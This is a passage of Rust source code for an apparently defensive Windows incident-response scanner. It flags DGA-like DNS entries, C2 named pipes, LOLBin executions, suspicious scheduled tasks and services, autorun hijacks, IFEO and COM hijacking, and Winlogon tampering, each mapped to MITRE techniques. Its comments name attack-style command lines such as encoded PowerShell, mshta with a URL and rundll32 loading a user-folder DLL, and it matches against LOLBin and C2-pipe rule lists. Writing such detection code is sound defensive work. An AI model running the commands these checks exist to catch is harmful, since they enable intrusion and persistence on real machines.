//! Дополнительные проверки и точки закрепления. Порт
//! `Invoke-IRAdditionalChecks` и `Invoke-IRPersistenceChecks` из IRScout:
//! DNS, именованные каналы, Prefetch, задачи, службы, автозапуск, Winlogon,
//! IFEO, папки автозагрузки, профили PowerShell, COM в HKCU.
//!
//! Ещё не перенесено (нужен COM/WMI или журнал событий): WMI-подписки,
//! Defender, события безопасности, BITS.

use crate::process::is_suspicious_service;
use crate::{winpath, FileInspector};
use serde::Serialize;
use smoky_core::command::Command;
use smoky_core::snapshot::{source, DnsEntry, IfeoEntry, PrefetchEntry, SystemSnapshot};
use smoky_core::{Finding, Rules, Severity};
use std::collections::BTreeMap;

pub(crate) fn mitre(ids: &[&str]) -> Vec<String> {
    ids.iter().map(|s| s.to_string()).collect()
}

fn info(category: &str, message: impl Into<String>) -> Finding {
    Finding::new(category, Severity::Info, message)
}

/// DNS: DGA-признаки (длинные случайные метки, цифры) — WARN;
/// совпадение только по редкому TLD — INFO (слабый сигнал сам по себе).
pub fn dns(snapshot: &SystemSnapshot, rules: &Rules) -> Vec<Finding> {
    const CAT: &str = "DNS Analysis";
    let net = &rules.network;
    // Имя без завершающей точки: WMI отдаёт `host.xyz.`, а шаблон TLD
    // привязан к концу строки
    let host = |e: &DnsEntry| e.entry.trim_end_matches('.').to_string();
    let is_dga = |e: &DnsEntry| {
        let h = host(e);
        net.dga_dns.is_match(&h) || h.chars().count() > 52
    };

    // Уникальные по запрошенному имени, без заглушек 0.0.0.0 (hosts-блокировки)
    // и без обратных зон (*.in-addr.arpa, *.ip6.arpa: длинные цепочки цифр —
    // это адрес, а не DGA)
    let mut unique: BTreeMap<&str, &DnsEntry> = BTreeMap::new();
    for e in &snapshot.dns {
        let h = host(e);
        if e.ttl > 0
            && e.data != "0.0.0.0"
            && !h.to_lowercase().ends_with(".arpa")
            && (net.suspicious_dns.is_match(&h) || is_dga(e))
        {
            unique.entry(e.entry.as_str()).or_insert(e);
        }
    }
    let (dga, tld): (Vec<&DnsEntry>, Vec<&DnsEntry>) =
        unique.values().copied().partition(|e| is_dga(e));

    let mut out = Vec::new();
    if !dga.is_empty() {
        out.push(
            Finding::new(
                CAT,
                Severity::Warn,
                format!(
                    "DGA-like DNS entries detected — possible C2 beaconing ({} entries)",
                    dga.len()
                ),
            )
            .with_mitre(mitre(&["T1071.004", "T1568.002"]))
            .with_data(&dga),
        );
    }
    if !tld.is_empty() {
        out.push(
            info(
                CAT,
                format!(
                    "DNS entries in uncommon TLDs ({}) — weak signal, review if correlated",
                    tld.len()
                ),
            )
            .with_mitre(mitre(&["T1071.004"]))
            .with_data(&tld),
        );
    }
    if unique.is_empty() {
        out.push(info(
            CAT,
            if snapshot.is_unread(source::DNS) {
                "DNS cache could not be read"
            } else {
                "No suspicious DNS entries found"
            },
        ));
    }
    out
}

#[derive(Serialize)]
struct PipeHit<'a> {
    pipe_name: &'a str,
    matched_prefix: &'a str,
}

/// Именованные каналы с префиксами C2-фреймворков (Cobalt Strike и т.п.).
pub fn pipes(snapshot: &SystemSnapshot, rules: &Rules) -> Vec<Finding> {
    const CAT: &str = "Named Pipes";
    let net = &rules.network;
    let hits: Vec<PipeHit> = snapshot
        .pipes
        .iter()
        .filter_map(|p| {
            let prefix = net.c2_pipe_prefixes.iter().find(|re| re.is_match(p))?;
            (!net.pipe_whitelist.iter().any(|re| re.is_match(p))).then(|| PipeHit {
                pipe_name: p,
                // Шаблон хранится с префиксом (?i) — показываем исходный
                matched_prefix: prefix.as_str().trim_start_matches("(?i)"),
            })
        })
        .collect();
    if hits.is_empty() {
        vec![info(
            CAT,
            if snapshot.is_unread(source::PIPES) {
                "Named pipes could not be read"
            } else {
                "No suspicious named pipes found"
            },
        )]
    } else {
        vec![Finding::new(
            CAT,
            Severity::Alert,
            format!(
                "Suspicious named pipes detected — possible C2 framework ({} pipes)",
                hits.len()
            ),
        )
        .with_mitre(mitre(&["T1071", "T1573"]))
        .with_data(&hits)]
    }
}

/// Prefetch: запуски LOLBin за последние 24 ч. certutil/mshta и т.п. — WARN,
/// powershell/cmd — INFO.
pub fn prefetch(snapshot: &SystemSnapshot, rules: &Rules) -> Vec<Finding> {
    const CAT: &str = "Prefetch Analysis";
    let Some(now) = snapshot.collected_at else {
        return Vec::new();
    };
    let since = now - chrono::Duration::hours(24);
    let pr = &rules.processes;
    let recent: Vec<&PrefetchEntry> = snapshot
        .prefetch
        .iter()
        .filter(|p| p.last_write > since && pr.prefetch_watch.contains(&p.exe_name.to_lowercase()))
        .collect();
    let (high, low): (Vec<&PrefetchEntry>, Vec<&PrefetchEntry>) = recent
        .iter()
        .partition(|p| pr.high_risk_lolbins.contains(&p.exe_name.to_lowercase()));

    let mut out = Vec::new();
    if !high.is_empty() {
        out.push(
            Finding::new(
                CAT,
                Severity::Warn,
                format!(
                    "High-risk LOLBin execution in last 24h ({} items)",
                    high.len()
                ),
            )
            .with_mitre(mitre(&["T1059", "T1218"]))
            .with_data(&high),
        );
    }
    if !low.is_empty() {
        out.push(
            info(
                CAT,
                format!(
                    "Common shell execution in last 24h: powershell/cmd ({} items)",
                    low.len()
                ),
            )
            .with_mitre(mitre(&["T1059"]))
            .with_data(&low),
        );
    }
    if recent.is_empty() {
        // Без прав папку не прочитать: «запусков нет» было бы неправдой
        out.push(if snapshot.prefetch.is_empty() && !snapshot.is_admin {
            info(CAT, "Prefetch not checked — run as administrator")
        } else {
            info(CAT, "No suspicious recent LOLBin executions in Prefetch")
                .with_data(snapshot.prefetch.iter().take(20).collect::<Vec<_>>())
        });
    }
    out
}

/// Раскрыть `%windir%`, `%SystemRoot%`, `%ProgramFiles%` в пути (в XML
/// задач они не раскрыты). Сравнение по ASCII-регистру: позиции считаются
/// в той же строке, поэтому не-ASCII символы (`İ`) не сдвигают границы.
pub(crate) fn expand_vars(s: &str, env: &smoky_core::snapshot::EnvPaths) -> String {
    let pf86 = format!("{} (x86)", env.program_files);
    let vars: [(&str, &str); 5] = [
        ("%windir%", &env.system_root),
        ("%systemroot%", &env.system_root),
        ("%programfiles%", &env.program_files),
        ("%programfiles(x86)%", &pf86),
        ("%programw6432%", &env.program_files),
    ];
    let mut out = String::with_capacity(s.len());
    let mut rest = s;
    'outer: while !rest.is_empty() {
        for (var, value) in vars {
            if rest.len() >= var.len()
                && rest.is_char_boundary(var.len())
                && rest[..var.len()].eq_ignore_ascii_case(var)
            {
                out.push_str(value);
                rest = &rest[var.len()..];
                continue 'outer;
            }
        }
        let ch = rest.chars().next().unwrap_or_default();
        out.push(ch);
        rest = &rest[ch.len_utf8()..];
    }
    out
}

/// Первый токен командной строки (путь к exe), без кавычек.
fn first_token(cmd: &str) -> String {
    let cmd = cmd.trim();
    if let Some(rest) = cmd.strip_prefix('"') {
        rest.split('"').next().unwrap_or_default().to_string()
    } else {
        cmd.split_whitespace()
            .next()
            .unwrap_or_default()
            .to_string()
    }
}

fn starts_with_ci(s: &str, prefix: &str) -> bool {
    s.len() >= prefix.len()
        && s.is_char_boundary(prefix.len())
        && s[..prefix.len()].eq_ignore_ascii_case(prefix)
}

/// Задачи планировщика, службы, Run-ключи.
pub fn tasks_services_autoruns(
    snapshot: &SystemSnapshot,
    rules: &Rules,
    files: &dyn FileInspector,
) -> Vec<Finding> {
    let mut out = Vec::new();
    let sr = &snapshot.env.system_root;

    // Каждое действие задачи: программа + аргументы. Задача «стандартная»,
    // только если ВСЕ её программы лежат в System32/SysWOW64 (после
    // нормализации `..`) и аргументы не похожи на атаку: иначе
    // `powershell -enc …`, `rundll32 C:\Users\…\x.dll` и `mshta http://…`
    // из System32 были бы невидимы.
    #[derive(Serialize)]
    struct TaskHit<'a> {
        #[serde(flatten)]
        task: &'a smoky_core::snapshot::ScheduledTask,
        signature: smoky_core::snapshot::SignatureInfo,
        #[serde(skip_serializing_if = "Vec::is_empty")]
        reasons: Vec<String>,
        #[serde(skip)]
        strong: bool,
    }
    let env = &snapshot.env;
    let pr = &rules.processes;
    let mut hits: Vec<TaskHit> = Vec::new();
    for task in snapshot.tasks.iter().filter(|t| !t.actions.is_empty()) {
        let actions: Vec<&str> = task.actions.split("; ").collect();
        let args: Vec<&str> = task.arguments.split("; ").collect();
        let mut reasons = Vec::new();
        let mut strong = false;
        let mut all_system = true;
        let mut main_exe = String::new();
        for (i, action) in actions.iter().enumerate() {
            let mut exe = expand_vars(action.trim().trim_matches('"'), env);
            let arg = expand_vars(args.get(i).copied().unwrap_or_default(), env);
            // Голое имя (`sc.exe`) планировщик ищет по PATH, начиная с
            // System32: считаем системным, только если там лежит
            // подписанный файл с этим именем
            let bare = !exe.contains(['\\', '/']);
            if bare {
                exe = format!(r"{sr}\System32\{exe}");
            }
            let in_system = if bare {
                files.signature(&exe).trusted
            } else {
                winpath::is_in_system_dirs(&exe, sr)
                    || winpath::normalize(&exe)
                        == winpath::normalize(&format!(r"{sr}\explorer.exe"))
            };
            if !in_system && main_exe.is_empty() {
                main_exe = exe.clone();
            }
            all_system &= in_system;
            let line = format!("{exe} {arg}");
            let line = Command::new(&line);
            if line.is_match(&rules.patterns.strong_cmdline)
                || line.is_match(&rules.patterns.lolbin_remote)
                || line.is_strong()
            {
                strong = true;
                reasons.push("Strong indicator in task command line".to_string());
            }
            let arg_cmd = Command::new(&arg);
            reasons.extend(
                pr.suspicious_args
                    .iter()
                    .filter(|a| arg_cmd.is_match(&a.pattern))
                    .map(|a| a.reason.clone()),
            );
            let exe_name = winpath::normalize(&exe)
                .rsplit('\\')
                .next()
                .unwrap_or_default()
                .to_string();
            if pr.lolbins.contains(&exe_name) {
                if rules.patterns.proxy_exec_target.is_match(&arg) {
                    reasons.push(format!("{exe_name} runs a script or URL: {arg}"));
                }
                // rundll32/regsvr32 с DLL вне системных каталогов
                let target = winpath::exe_of_cmdline(&arg);
                let target = target.split(',').next().unwrap_or_default();
                if (exe_name == "rundll32.exe" || exe_name == "regsvr32.exe")
                    && target.contains('\\')
                    && !winpath::is_protected_install_dir(target, sr, &env.program_files)
                {
                    reasons.push(format!("{exe_name} loads a DLL from {target}"));
                }
            }
        }
        if main_exe.is_empty() {
            main_exe = expand_vars(actions[0].trim().trim_matches('"'), env);
        }
        let reasons: Vec<String> = {
            let mut seen = std::collections::BTreeSet::new();
            reasons
                .into_iter()
                .filter(|r| seen.insert(r.clone()))
                .collect()
        };
        if all_system && reasons.is_empty() {
            continue;
        }
        let signature = files.signature(&main_exe);
        // Whitelist по имени (с якорем в начале) действует только для
        // подписанной программы без подозрительных аргументов
        let whitelisted = rules
            .persistence
            .task_whitelist
            .iter()
            .any(|re| re.is_match(&task.name));
        if whitelisted && signature.trusted && reasons.is_empty() {
            continue;
        }
        hits.push(TaskHit {
            task,
            signature,
            reasons,
            strong,
        });
    }
    let (suspicious, rest): (Vec<TaskHit>, Vec<TaskHit>) =
        hits.into_iter().partition(|h| !h.reasons.is_empty());
    let (signed, unsigned): (Vec<TaskHit>, Vec<TaskHit>) =
        rest.into_iter().partition(|h| h.signature.trusted);
    if !suspicious.is_empty() {
        let sev = if suspicious.iter().any(|h| h.strong) {
            Severity::Alert
        } else {
            Severity::Warn
        };
        out.push(
            Finding::new(
                "Scheduled Tasks",
                sev,
                format!(
                    "Scheduled tasks with suspicious command lines ({})",
                    suspicious.len()
                ),
            )
            .with_mitre(mitre(&["T1053.005", "T1218"]))
            .with_data(&suspicious),
        );
    }
    if !unsigned.is_empty() {
        out.push(
            Finding::new(
                "Scheduled Tasks",
                Severity::Warn,
                format!("Non-standard scheduled tasks found ({})", unsigned.len()),
            )
            .with_mitre(mitre(&["T1053.005"]))
            .with_data(&unsigned),
        );
    }
    if !signed.is_empty() {
        out.push(
            info(
                "Scheduled Tasks",
                format!(
                    "Non-standard scheduled tasks with signed programs ({}) — likely updaters",
                    signed.len()
                ),
            )
            .with_mitre(mitre(&["T1053.005"]))
            .with_data(&signed),
        );
    }
    if suspicious.is_empty() && unsigned.is_empty() && signed.is_empty() {
        out.push(info(
            "Scheduled Tasks",
            // Описания заданий читает только администратор
            if snapshot.tasks.is_empty() && !snapshot.is_admin {
                "Scheduled tasks not checked — run as administrator"
            } else {
                "No non-standard scheduled tasks found"
            },
        ));
    }

    let susp: Vec<_> = snapshot
        .services
        .iter()
        .filter(|s| is_suspicious_service(s, &snapshot.env))
        .collect();
    out.push(if susp.is_empty() {
        info("Windows Services", "No suspicious services found")
    } else {
        Finding::new(
            "Windows Services",
            Severity::Warn,
            format!("Suspicious services detected ({})", susp.len()),
        )
        .with_mitre(mitre(&["T1543.003"]))
        .with_data(&susp)
    });

    if !snapshot.autoruns.is_empty() {
        out.push(
            info(
                "Autorun Entries",
                format!(
                    "Registry autorun entries found ({})",
                    snapshot.autoruns.len()
                ),
            )
            .with_mitre(mitre(&["T1547.001"]))
            .with_data(&snapshot.autoruns),
        );
    }
    out
}

/// Программы автозапуска (Run, службы, задания) с полным путём: источник,
/// запись и путь к exe.
pub fn autorun_exes(snapshot: &SystemSnapshot) -> Vec<(&'static str, String, String)> {
    let env = &snapshot.env;
    // Полный путь из командной строки: без неразвёрнутых переменных и
    // относительных путей (их Windows ищет по своим правилам)
    let resolve = |cmd: &str| -> Option<String> {
        let cmd = expand_vars(cmd.trim(), env);
        let exe = winpath::exe_of_cmdline(&cmd);
        let exe = exe.trim_start_matches(r"\??\").trim().to_string();
        let b = exe.as_bytes();
        let absolute = b.len() > 3 && b[0].is_ascii_alphabetic() && &b[1..3] == b":\\";
        (absolute && !exe.contains('%')).then_some(exe)
    };
    let mut targets: Vec<(&'static str, String, String)> = Vec::new();
    for a in &snapshot.autoruns {
        if let Some(exe) = resolve(&a.value) {
            targets.push(("Run key", format!("{}\\{}", a.key, a.name), exe));
        }
    }
    for svc in &snapshot.services {
        if let Some(exe) = resolve(&svc.path_name) {
            targets.push(("Service", svc.name.clone(), exe));
        }
    }
    for t in &snapshot.tasks {
        for action in t.actions.split("; ").filter(|a| !a.trim().is_empty()) {
            let quoted = format!("\"{}\"", action.trim().trim_matches('"'));
            if let Some(exe) = resolve(&quoted) {
                targets.push(("Scheduled task", t.name.clone(), exe));
            }
        }
    }
    targets
}

/// Цели автозапуска: Run-ключи, службы, задачи, папки автозагрузки.
///
/// - Обманчивое имя программы (двойное расширение, RLO) — WARN.
/// - Имя на одну опечатку от системного (`svhcost.exe`) вне System32 — WARN.
/// - Подпись есть, но файл изменили после подписания — WARN.
/// - Программы нет на диске, а путь в папке, куда пишет обычный
///   пользователь, — WARN: любой процесс может положить туда свой файл, и
///   его запустит система (T1574, захват осиротевшего пути).
/// - Программы нет в защищённой папке — INFO: обычно остаток удалённого
///   софта.
pub fn autorun_targets(
    snapshot: &SystemSnapshot,
    rules: &Rules,
    files: &dyn FileInspector,
) -> Vec<Finding> {
    #[derive(Serialize)]
    struct Target {
        source: &'static str,
        entry: String,
        path: String,
        #[serde(skip_serializing_if = "String::is_empty")]
        reason: String,
    }
    let env = &snapshot.env;
    let sr = &env.system_root;
    let targets = autorun_exes(snapshot);

    let pr = &rules.processes;
    let mut deceptive = Vec::new();
    let mut lookalikes = Vec::new();
    let mut tampered = Vec::new();
    let mut hijackable = Vec::new();
    let mut leftovers = Vec::new();
    let mut seen = std::collections::BTreeSet::new();
    for (source, entry, exe) in targets {
        if !seen.insert((source, entry.clone(), exe.to_lowercase())) {
            continue;
        }
        let name = exe.rsplit('\\').next().unwrap_or(&exe);
        if let Some(d) = smoky_core::filename::deceptive(name, &rules.files) {
            deceptive.push(Target {
                source,
                entry: entry.clone(),
                path: exe.clone(),
                reason: d.reason,
            });
        }
        let stem = name
            .rsplit_once('.')
            .map_or(name, |(s, _)| s)
            .to_lowercase();
        if !pr.system.contains(&stem) && !winpath::is_trusted_system_binary(&exe, sr) {
            if let Some(t) =
                smoky_core::filename::lookalike(&stem, &pr.lookalike_targets, &pr.system_sounding)
            {
                lookalikes.push(Target {
                    source,
                    entry: entry.clone(),
                    path: exe.clone(),
                    reason: format!("imitates {t}.exe"),
                });
            }
        }
        if files.exists(&exe) {
            if files.signature(&exe).is_tampered() {
                tampered.push(Target {
                    source,
                    entry,
                    path: exe.clone(),
                    reason: "signed, but the file was modified after signing".into(),
                });
            }
            continue;
        }
        let t = Target {
            source,
            entry,
            path: exe.clone(),
            reason: String::new(),
        };
        if winpath::is_protected_install_dir(&exe, sr, &env.program_files) {
            leftovers.push(t);
        } else {
            hijackable.push(t);
        }
    }
    for item in &snapshot.persistence.startup {
        if let Some(d) = smoky_core::filename::deceptive(&item.name, &rules.files) {
            deceptive.push(Target {
                source: "Startup folder",
                entry: item.name.clone(),
                path: format!("{}\\{}", item.folder, item.name),
                reason: d.reason,
            });
        }
    }

    let mut out = Vec::new();
    if !deceptive.is_empty() {
        out.push(
            Finding::new(
                "Autorun Targets",
                Severity::Warn,
                format!(
                    "Autostart programs with deceptive file names ({})",
                    deceptive.len()
                ),
            )
            .with_mitre(mitre(&["T1036.007", "T1547.001"]))
            .with_data(&deceptive),
        );
    }
    if !lookalikes.is_empty() {
        out.push(
            Finding::new(
                "Autorun Targets",
                Severity::Warn,
                format!(
                    "Autostart programs with names imitating system files ({})",
                    lookalikes.len()
                ),
            )
            .with_mitre(mitre(&["T1036.005", "T1547.001"]))
            .with_data(&lookalikes),
        );
    }
    if !tampered.is_empty() {
        out.push(
            Finding::new(
                "Autorun Targets",
                Severity::Warn,
                format!(
                    "Autostart programs modified after signing ({}) — the signature no longer matches the file",
                    tampered.len()
                ),
            )
            .with_mitre(mitre(&["T1036.001", "T1547.001"]))
            .with_data(&tampered),
        );
    }
    if !hijackable.is_empty() {
        out.push(
            Finding::new(
                "Autorun Targets",
                Severity::Warn,
                format!(
                    "Autostart entries point to missing files in user-writable folders ({}) — any program can plant a file there",
                    hijackable.len()
                ),
            )
            .with_mitre(mitre(&["T1574", "T1547.001"]))
            .with_data(&hijackable),
        );
    }
    if !leftovers.is_empty() {
        out.push(
            info(
                "Autorun Targets",
                format!(
                    "Autostart entries point to missing files ({}) — likely leftovers of removed software",
                    leftovers.len()
                ),
            )
            .with_data(&leftovers),
        );
    }
    out
}

/// Winlogon Shell/Userinit: всё, кроме explorer.exe и стандартного userinit, — ALERT.
pub fn winlogon(snapshot: &SystemSnapshot) -> Vec<Finding> {
    const CAT: &str = "Winlogon";
    let Some(w) = &snapshot.persistence.winlogon else {
        return Vec::new();
    };
    let shell = w.shell.trim();
    let userinit = w.userinit.trim().trim_end_matches(',');
    let default_userinit = format!(r"{}\system32\userinit.exe", snapshot.env.system_root);
    let user_shell = w.user_shell.trim();
    let shell_ok = (shell.is_empty() || shell.eq_ignore_ascii_case("explorer.exe"))
        && (user_shell.is_empty() || user_shell.eq_ignore_ascii_case("explorer.exe"));
    let userinit_ok = userinit.is_empty() || userinit.eq_ignore_ascii_case(&default_userinit);
    if shell_ok && userinit_ok {
        vec![info(CAT, "Winlogon Shell/Userinit are default")]
    } else {
        vec![Finding::new(
            CAT,
            Severity::Alert,
            "Winlogon Shell/Userinit modified — persistence via logon process",
        )
        .with_mitre(mitre(&["T1547.004"]))
        .with_data(w)]
    }
}

/// IFEO: серьёзность зависит от ЦЕЛИ перехвата:
/// - инструмент безопасности/анализа → ALERT (саботаж, чем бы ни перехватывали);
/// - посторонний debugger (не taskkill) → ALERT (запуск кода вместо цели);
/// - taskkill на телеметрию → INFO (privacy-твик);
/// - taskkill на что-то ещё → WARN.
pub fn ifeo(snapshot: &SystemSnapshot, rules: &Rules) -> Vec<Finding> {
    const CAT: &str = "IFEO Hijack";
    let ps = &rules.persistence;
    let all: Vec<&IfeoEntry> = snapshot
        .persistence
        .ifeo
        .iter()
        .filter(|e| e.kind != "VerifierDlls")
        .filter(|e| {
            // Whitelist — точное имя файла отладчика, и путь (если указан)
            // в защищённом каталоге: `C:\Temp\vsjitdebugger.exe` не проходит.
            // Голое имя Windows ищет в System32 — так его и прописывает VS.
            let exe = winpath::exe_of_cmdline(&e.debugger);
            let file = winpath::normalize(&exe)
                .rsplit('\\')
                .next()
                .unwrap_or_default()
                .to_string();
            let bare = !exe.contains(['\\', '/']);
            !(ps.ifeo_whitelist.contains(&file)
                && (bare
                    || winpath::is_protected_install_dir(
                        &exe,
                        &snapshot.env.system_root,
                        &snapshot.env.program_files,
                    )))
        })
        .collect();
    let is_taskkill = |e: &&IfeoEntry| {
        e.debugger
            .to_lowercase()
            .contains(r"\system32\taskkill.exe")
    };
    let (security, rest): (Vec<&IfeoEntry>, Vec<&IfeoEntry>) = all
        .iter()
        .partition(|e| ps.ifeo_security_targets.contains(&e.target.to_lowercase()));
    // Отладчик-программа из Program Files на месте инструмента безопасности —
    // обычно замена диспетчера задач (Process Explorer и т.п.): WARN, не ALERT
    let pf = &snapshot.env.program_files;
    let in_program_files = |e: &&IfeoEntry| {
        let exe = first_token(&e.debugger);
        !is_taskkill(e)
            && (starts_with_ci(&exe, &format!("{pf}\\"))
                || starts_with_ci(&exe, &format!("{pf} (x86)\\")))
    };
    let (replacement, security): (Vec<&IfeoEntry>, Vec<&IfeoEntry>) =
        security.into_iter().partition(in_program_files);
    let (kill, bad_dbg): (Vec<&IfeoEntry>, Vec<&IfeoEntry>) =
        rest.into_iter().partition(is_taskkill);
    let (tweak, kill_odd): (Vec<&IfeoEntry>, Vec<&IfeoEntry>) = kill
        .into_iter()
        .partition(|e| ps.ifeo_telemetry_targets.contains(&e.target.to_lowercase()));

    let mut out = Vec::new();
    if !security.is_empty() {
        out.push(
            Finding::new(
                CAT,
                Severity::Alert,
                format!(
                    "IFEO debugger set on SECURITY/ANALYSIS tool(s) ({}) — defense sabotage",
                    security.len()
                ),
            )
            .with_mitre(mitre(&["T1546.012", "T1562.001"]))
            .with_data(&security),
        );
    }
    if !replacement.is_empty() {
        out.push(
            Finding::new(
                CAT,
                Severity::Warn,
                format!(
                    "IFEO redirects security/analysis tool(s) to a program in Program Files ({}) — \
                     likely a Task Manager replacement, verify",
                    replacement.len()
                ),
            )
            .with_mitre(mitre(&["T1546.012"]))
            .with_data(&replacement),
        );
    }
    if !bad_dbg.is_empty() {
        out.push(
            Finding::new(
                CAT,
                Severity::Alert,
                format!(
                    "IFEO debugger hijack for {} executable(s) — arbitrary code runs instead of target",
                    bad_dbg.len()
                ),
            )
            .with_mitre(mitre(&["T1546.012"]))
            .with_data(&bad_dbg),
        );
    }
    if !kill_odd.is_empty() {
        out.push(
            Finding::new(
                CAT,
                Severity::Warn,
                format!(
                    "IFEO taskkill entries for non-telemetry target(s) ({}) — verify",
                    kill_odd.len()
                ),
            )
            .with_mitre(mitre(&["T1546.012"]))
            .with_data(&kill_odd),
        );
    }
    if !tweak.is_empty() {
        out.push(
            info(
                CAT,
                format!(
                    "IFEO taskkill on telemetry binaries ({}) — privacy tweak (O&O ShutUp10 etc.)",
                    tweak.len()
                ),
            )
            .with_mitre(mitre(&["T1546.012"]))
            .with_data(&tweak),
        );
    }
    // Application Verifier: своя DLL в каждом запуске процесса. У
    // разработчиков бывает (vfbasics.dll и т.п. из Windows SDK), поэтому
    // WARN; на инструменте безопасности или системном процессе — ALERT
    let verifier: Vec<&IfeoEntry> = snapshot
        .persistence
        .ifeo
        .iter()
        .filter(|e| e.kind == "VerifierDlls")
        .collect();
    if !verifier.is_empty() {
        let critical = verifier.iter().any(|e| {
            let t = e.target.to_lowercase();
            ps.ifeo_security_targets.contains(&t)
                || rules.processes.system.contains(t.trim_end_matches(".exe"))
                || rules.processes.system.contains(&t)
        });
        out.push(
            Finding::new(
                CAT,
                if critical { Severity::Alert } else { Severity::Warn },
                format!(
                    "Application Verifier DLL injected via IFEO into {} — loads on every start of the process",
                    verifier
                        .iter()
                        .map(|e| e.target.as_str())
                        .collect::<Vec<_>>()
                        .join(", ")
                ),
            )
            .with_mitre(mitre(&["T1546.012", "T1574"]))
            .with_data(&verifier),
        );
    }
    if all.is_empty() && verifier.is_empty() {
        out.push(info(CAT, "No IFEO debugger hijacks found"));
    }
    out
}

/// Цель ярлыка — системная программа-посредник (LOLBin) или `cmd.exe`.
pub fn runs_lolbin(target: &str, rules: &Rules) -> bool {
    let base = target
        .rsplit(['\\', '/'])
        .next()
        .unwrap_or_default()
        .trim_matches('"')
        .to_lowercase();
    !base.is_empty()
        && (base == "cmd.exe"
            || rules
                .processes
                .lolbins
                .iter()
                .any(|b| b.eq_ignore_ascii_case(&base)))
}

/// Команда ярлыка запускает скрипт, URL, закодированную команду или
/// программу из временной папки.
pub fn suspicious_link(command: &str, snapshot: &SystemSnapshot, rules: &Rules) -> bool {
    let pt = &rules.patterns;
    let l = command.to_lowercase();
    let c = Command::new(command);
    let lolbin = rules
        .processes
        .lolbins
        .iter()
        .chain(["cmd.exe".to_string()].iter())
        .any(|b| l.contains(b.as_str()));
    c.is_match(&pt.strong_cmdline)
        || c.is_match(&pt.powershell_suspicious)
        || c.is_strong()
        || (lolbin && c.is_match(&pt.proxy_exec_target))
        || snapshot
            .env
            .temp_roots
            .iter()
            .any(|t| !t.is_empty() && l.contains(&t.to_lowercase()))
}

/// Автозапуск (ключи Run, папки автозагрузки) запускает файл с пометкой
/// «скачано из интернета». Установщики пометку не переносят, поэтому у
/// установленных программ её обычно нет; есть — у скачанного и сразу
/// поставленного в автозапуск.
pub fn downloaded_autostart(snapshot: &SystemSnapshot) -> Vec<Finding> {
    #[derive(Serialize)]
    struct Item<'a> {
        source: &'a str,
        entry: String,
        command: String,
        zone: &'a smoky_core::snapshot::ZoneInfo,
    }
    let mut items = Vec::new();
    for a in &snapshot.autoruns {
        if let Some(z) = a.zone.as_ref().filter(|z| z.is_internet()) {
            items.push(Item {
                source: "Run key",
                entry: format!("{}\\{}", a.key, a.name),
                command: a.value.clone(),
                zone: z,
            });
        }
    }
    for s in &snapshot.persistence.startup {
        let zone = [&s.target_zone, &s.zone]
            .into_iter()
            .flatten()
            .find(|z| z.is_internet());
        if let Some(z) = zone {
            items.push(Item {
                source: "Startup folder",
                entry: format!("{}\\{}", s.folder, s.name),
                command: s
                    .link
                    .as_ref()
                    .map(|l| l.command_line())
                    .unwrap_or_default(),
                zone: z,
            });
        }
    }
    if items.is_empty() {
        return Vec::new();
    }
    vec![Finding::new(
        "Autoruns",
        Severity::Warn,
        format!(
            "Autostart runs files downloaded from the internet ({})",
            items.len()
        ),
    )
    .with_mitre(mitre(&["T1547.001", "T1204.002"]))
    .with_data(&items)]
}

/// Папки автозагрузки, профили PowerShell, COM в HKCU.
pub fn startup_profiles_com(snapshot: &SystemSnapshot, rules: &Rules) -> Vec<Finding> {
    let p = &snapshot.persistence;
    let mut out = Vec::new();

    // Ярлык в автозагрузке, который запускает интерпретатор со скриптом,
    // URL или закодированной командой, — то же, что скрипт в автозагрузке
    let bad_links: Vec<_> = p
        .startup
        .iter()
        .filter(|s| s.extension == ".lnk" && !s.link_strings.is_empty())
        .filter(|s| {
            suspicious_link(&s.link_strings, snapshot, rules)
                || s.link
                    .as_ref()
                    .is_some_and(|l| l.hidden_window() && runs_lolbin(&l.target, rules))
        })
        .collect();
    if !bad_links.is_empty() {
        out.push(
            Finding::new(
                "Startup Folder",
                Severity::Warn,
                format!(
                    "Startup shortcuts run scripts, URLs or programs from temp folders ({})",
                    bad_links.len()
                ),
            )
            .with_mitre(mitre(&["T1547.001", "T1547.009"]))
            .with_data(&bad_links),
        );
    }

    const RISKY: &[&str] = &[
        ".exe", ".vbs", ".js", ".jse", ".bat", ".cmd", ".ps1", ".hta", ".scr",
    ];
    let risky: Vec<_> = p
        .startup
        .iter()
        .filter(|s| RISKY.contains(&s.extension.as_str()))
        .collect();
    if !risky.is_empty() {
        out.push(
            Finding::new(
                "Startup Folder",
                Severity::Warn,
                format!(
                    "Executable/script directly in Startup folder ({})",
                    risky.len()
                ),
            )
            .with_mitre(mitre(&["T1547.001"]))
            .with_data(&risky),
        );
    }
    out.push(if p.startup.is_empty() {
        info("Startup Folder", "Startup folders are empty")
    } else {
        info(
            "Startup Folder",
            format!("Startup folder items ({})", p.startup.len()),
        )
        .with_mitre(mitre(&["T1547.001"]))
        .with_data(&p.startup)
    });

    if !p.ps_profiles.is_empty() {
        out.push(
            info(
                "PowerShell Profiles",
                format!(
                    "PowerShell profile file(s) exist ({}) — executed on every shell start, review content",
                    p.ps_profiles.len()
                ),
            )
            .with_mitre(mitre(&["T1546.013"]))
            .with_data(&p.ps_profiles),
        );
    }

    let com_temp: Vec<_> = p
        .com
        .iter()
        .filter(|c| {
            let d = c.dll.to_lowercase();
            d.contains(r"\temp\") || d.contains(r"\downloads\")
        })
        .collect();
    if !com_temp.is_empty() {
        out.push(
            Finding::new(
                "COM Hijacking",
                Severity::Warn,
                format!(
                    "Per-user COM object(s) loading DLL from Temp/Downloads ({})",
                    com_temp.len()
                ),
            )
            .with_mitre(mitre(&["T1546.015"]))
            .with_data(&com_temp),
        );
    }
    if !p.com.is_empty() {
        out.push(
            info(
                "COM Hijacking",
                format!(
                    "Per-user COM registrations in HKCU ({}) — normal for Teams/OneDrive etc.",
                    p.com.len()
                ),
            )
            .with_mitre(mitre(&["T1546.015"]))
            .with_data(p.com.iter().take(30).collect::<Vec<_>>()),
        );
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use chrono::{Duration, Local};
    use smoky_core::snapshot::{ComEntry, EnvPaths, ScheduledTask, StartupItem, WinlogonInfo};

    struct SignedFiles(&'static [&'static str]);

    impl FileInspector for SignedFiles {
        fn signature(&self, path: &str) -> smoky_core::snapshot::SignatureInfo {
            let trusted = self.0.iter().any(|p| p.eq_ignore_ascii_case(path));
            smoky_core::snapshot::SignatureInfo {
                status: if trusted { "Valid" } else { "NotSigned" }.into(),
                signer: String::new(),
                trusted,
                ..Default::default()
            }
        }
        fn sha256(&self, _path: &str) -> Option<String> {
            None
        }
